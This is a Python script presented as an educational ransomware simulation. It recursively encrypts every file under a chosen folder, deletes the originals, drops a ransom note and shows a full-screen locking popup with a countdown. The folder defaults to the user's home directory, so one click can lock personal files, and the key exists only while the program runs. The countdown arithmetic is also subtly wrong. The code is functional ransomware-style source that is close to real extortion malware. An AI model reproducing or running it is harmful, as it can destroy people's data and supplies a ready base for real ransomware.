#!/usr/bin/env python3
"""
SafeLockSim - minimal cross-platform ransomware simulation (educational)
Uses only standard library modules:
    os, sys, random, string, hashlib, socket, urllib.request
    pathlib.Path
    tkinter (tk, filedialog, messagebox)
Features:
 - Encrypt / Decrypt simulation (reversible XOR keystream)
 - Full-screen ransom popup with flashing warning and countdown
 - Simple, dependency-free UI
WARNING: Run only on disposable test folders.I am not responsible for misuse of this code.
"""
import os
import sys
import random
import string
import hashlib
import socket
import urllib.request
import platform
from pathlib import Path
import tkinter as tk
from tkinter import filedialog, messagebox

# ---------- constants ----------
APP_NAME = "SafeLockSim"
NOTE_FILENAME = "README_DECRYPT.txt"
LOCK_EXT = ".locked"

# ---------- crypto helpers ----------
def generate_unlock_code(length=12):
    chars = string.ascii_uppercase + string.digits
    return "DEMO-" + "".join(random.choice(chars) for _ in range(length))

def keystream(key: str, length: int) -> bytes:
    out = bytearray()
    counter = 0
    kb = key.encode("utf-8", errors="ignore")
    while len(out) < length:
        h = hashlib.sha256(kb + counter.to_bytes(8, "little")).digest()
        out.extend(h)
        counter += 1
    return bytes(out[:length])

def xor_transform(data: bytes, key: str) -> bytes:
    ks = keystream(key, len(data))
    return bytes(a ^ b for a, b in zip(data, ks))

# ---------- file ops ----------
def write_ransom_note(folder: Path, unlock_code: str):
    note = f"""###############################
#   SAFE RANSOMWARE SIMULATION #
###############################

This folder has been locked by a SAFE ransomware simulation for training purposes.
This is reversible and contains no real malware.

Unlock Code (training only):
    {unlock_code}

To exit the ransom window press Ctrl+Shift+Q
"""
    try:
        (folder / NOTE_FILENAME).write_text(note, encoding="utf-8")
    except Exception as e:
        print("[!] Failed to write ransom note:", e)

def process_files(folder: Path, key: str, encrypt: bool = True):
    """
    - encrypt=True: XOR-transform files and append .locked
    - encrypt=False: XOR-transform .locked files and remove .locked
    """
    if not folder.is_dir():
        raise ValueError("Selected path is not a directory")

    targets = []
    for p in folder.rglob("*"):
        if not p.is_file():
            continue
        if p.name == NOTE_FILENAME:
            continue
        if encrypt:
            # skip already locked files
            if p.suffix == LOCK_EXT:
                continue
            targets.append(p)
        else:
            # decrypt only files with .locked suffix
            if p.suffix == LOCK_EXT:
                targets.append(p)

    for p in targets:
        try:
            data = p.read_bytes()
            out = xor_transform(data, key)
            if encrypt:
                # preserve existing suffix and add .locked
                new_suffix = (p.suffix + LOCK_EXT) if p.suffix else LOCK_EXT
                out_path = p.with_suffix(new_suffix)
                out_path.write_bytes(out)
                p.unlink(missing_ok=True)
            else:
                # remove last suffix (i.e., .locked)
                out_path = p.with_suffix("")
                out_path.write_bytes(out)
                p.unlink(missing_ok=True)
        except Exception as e:
            print(f"[!] Error processing {p}: {e}")

# ---------- benign actions (optional) ----------
def benign_network_activity():
    results = []
    try:
        with urllib.request.urlopen("https://example.com", timeout=3) as resp:
            results.append(f"HTTP GET example.com -> {resp.status}")
    except Exception as e:
        results.append(f"HTTP GET example.com failed: {e}")
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(2)
        s.connect(("93.184.216.34", 80))  # example.com IP
        s.sendall(b"GET / HTTP/1.0\r\nHost: example.com\r\n\r\n")
        s.close()
        results.append("Raw socket connect OK")
    except Exception as e:
        results.append(f"Socket connect failed: {e}")
    return results

# ---------- UI ----------
class SafeLockApp:
    def __init__(self, root: tk.Tk):
        self.root = root
        self.root.title(APP_NAME)
        self.root.geometry("820x520")
        self.unlock_code = generate_unlock_code()
        print("[INFO] Unlock code:", self.unlock_code)

        # UI variables
        self.target_dir = tk.StringVar(value=str(Path.home()))
        self.sim_net = tk.BooleanVar(value=True)

        # Top frame (use plain tk widgets for cross-platform predictability)
        top_frame = tk.Frame(root)
        top_frame.pack(fill="x", padx=10, pady=8)
        

        tk.Label(top_frame, text="SAFE Ransomware Simulation", font=("Courier", 16, "bold"), fg="red").pack(anchor="w")

        row = tk.Frame(root)
        row.pack(fill="x", padx=10, pady=6)
        tk.Label(row, text="Test Folder:").pack(side="left")
        self.dir_entry = tk.Entry(row, textvariable=self.target_dir, width=60)
        self.dir_entry.pack(side="left", padx=6)
        tk.Button(row, text="Browse", command=self.choose_dir).pack(side="left")

        opts = tk.Frame(root)
        opts.pack(fill="x", padx=10, pady=4)
        tk.Checkbutton(opts, text="Simulate network activity", variable=self.sim_net).pack(side="left")

        btns = tk.Frame(root)
        btns.pack(padx=10, pady=8)
        self.btn_encrypt = tk.Button(btns, text="Encrypt (SIM)", width=14, command=self.on_encrypt)
        self.btn_encrypt.pack(side="left", padx=6)
        self.btn_decrypt = tk.Button(btns, text="Decrypt (SIM)", width=14, command=self.on_decrypt)
        self.btn_decrypt.pack(side="left", padx=6)

        # Log
        self.log = tk.Text(root, height=18, bg="#111111", fg="#b8ffb8", insertbackground="white", font=("Courier", 10))
        self.log.pack(fill="both", expand=True, padx=10, pady=(0,8))
        self.log_insert("Ready. Select a test folder and press Encrypt.\n")

        # Status
        self.status_label = tk.Label(root, text="Status: Idle", anchor="w")
        self.status_label.pack(fill="x", padx=10, pady=(0,8))

    def choose_dir(self):
        d = filedialog.askdirectory(initialdir=self.target_dir.get() or str(Path.home()))
        if d:
            self.target_dir.set(d)

    def log_insert(self, text: str):
        try:
            self.log.insert("end", text)
            self.log.see("end")
        except Exception:
            pass

    def safe_beep(self):
        try:
            if platform.system() == "Windows":
                import winsound
                winsound.Beep(1000, 350)
            else:
                # terminal bell — safe cross-platform fallback
                print("\a", end="", flush=True)
        except Exception:
            pass

    def on_encrypt(self):
        folder = Path(self.target_dir.get())
        if not folder.exists() or not folder.is_dir():
            messagebox.showerror("Error", "Please select a valid directory")
            return
        # disable buttons while processing
        self.btn_encrypt.config(state="disabled")
        self.btn_decrypt.config(state="disabled")
        self.status_label.config(text="Status: Encrypting (simulation)...")
        self.root.update_idletasks()

        # optional benign network actions
        if self.sim_net.get():
            for line in benign_network_activity():
                self.log_insert("[Net] " + line + "\n")

        write_ransom_note(folder, self.unlock_code)
        try:
            process_files(folder, self.unlock_code, encrypt=True)
            self.log_insert("[Files] Encryption simulation complete. Note created.\n")
        except Exception as e:
            self.log_insert(f"[!] Encryption error: {e}\n")
            messagebox.showerror("Error", f"Encryption error: {e}")
        finally:
            self.btn_encrypt.config(state="normal")
            self.btn_decrypt.config(state="normal")
            self.status_label.config(text="Status: Idle")

        # show the ransom popup
        self.show_ransom_popup()

    def on_decrypt(self):
        folder = Path(self.target_dir.get())
        if not folder.exists() or not folder.is_dir():
            messagebox.showerror("Error", "Please select a valid directory")
            return
        self.btn_encrypt.config(state="disabled")
        self.btn_decrypt.config(state="disabled")
        self.status_label.config(text="Status: Decrypting (simulation)...")
        self.root.update_idletasks()

        try:
            process_files(folder, self.unlock_code, encrypt=False)
            note = folder / NOTE_FILENAME
            if note.exists():
                note.unlink(missing_ok=True)
            self.log_insert("[Files] Decryption simulation complete. Note removed.\n")
        except Exception as e:
            self.log_insert(f"[!] Decryption error: {e}\n")
            messagebox.showerror("Error", f"Decryption error: {e}")
        finally:
            self.btn_encrypt.config(state="normal")
            self.btn_decrypt.config(state="normal")
            self.status_label.config(text="Status: Idle")

    def show_ransom_popup(self, countdown_seconds: int = 60):
        top = tk.Toplevel(self.root)
        # try fullscreen; fallback to maximized
        try:
            top.attributes("-fullscreen", True)
        except Exception:
            try:
                top.state("zoomed")
            except Exception:
                top.geometry("900x600")
        top.configure(bg="black")
        top.title("SAFE Ransomware Simulation - Demo")
        top.transient(self.root)
        try:
            top.grab_set()
        except Exception:
            pass

        self.safe_beep()

        warning = tk.Label(top, text="⚠️  YOUR FILES ARE LOCKED  ⚠️", fg="red", bg="black", font=("Courier", 34, "bold"))
        warning.pack(pady=(30,10))
                
        # flashing
        flash_state = {"on": True}
        def flash():
            flash_state["on"] = not flash_state["on"]
            warning.config(fg="red" if flash_state["on"] else "black")
            top.after(500, flash)
        flash()

        countdown = tk.Label(top, text="", fg="white", bg="black", font=("Courier", 26))
        countdown.pack(pady=(8,14))

        info = tk.Label(top,
                        text=f"This is a SAFE simulation for training.\nUnlock Code: {self.unlock_code}\nEnter the code below to decrypt files.",
                        fg="white", bg="black", font=("Courier", 14), justify="center")
        info.pack(pady=6)

        code_var = tk.StringVar()
        entry = tk.Entry(top, textvariable=code_var, font=("Courier", 18), justify="center", width=30)
        entry.pack(pady=8)
        entry.focus_set()

        status = tk.Label(top, text="", fg="white", bg="black", font=("Courier", 14))
        status.pack(pady=(6,12))

        remaining = {"secs": countdown_seconds}
        def tick():
            s = remaining["secs"]
            m, sec = divmod(s, 120)
            countdown.config(text=f"Time Left: {m:02}:{sec:02}")
            if s > 0:
                remaining["secs"] -= 1
                top.after(1000, tick)
            else:
                countdown.config(text="TIME OVER!", fg="red")
                entry.config(state="disabled")
                decrypt_btn.config(state="disabled")
        tick()
        


        def attempt_unlink(event=None):
            val = code_var.get().strip()
            if not val:
                return
            if val == self.unlock_code:
                status.config(text="✅ Correct code. Decrypting...", fg="green")
                # perform decrypt
                try:
                    self.on_decrypt()
                except Exception:
                    pass
                try:
                    top.grab_release()
                except Exception:
                    pass
                top.destroy()
            else:
                status.config(text="❌ Incorrect code", fg="red")
                self.safe_beep()

        decrypt_btn = tk.Button(top, text="Decrypt", width=12, command=attempt_unlink)
        decrypt_btn.pack(pady=(4,20))
        entry.bind("<Return>", attempt_unlink)

        # allow closing with Ctrl+Shift+Q
        def close_shortcut(event=None):
            try:
                top.grab_release()
            except Exception:
                pass
            top.destroy()
        top.bind("<Control-Shift-q>", close_shortcut)

# ---------- main ----------
def main():
    root = tk.Tk()
    app = SafeLockApp(root)
    root.mainloop()

if __name__ == "__main__":
    main()
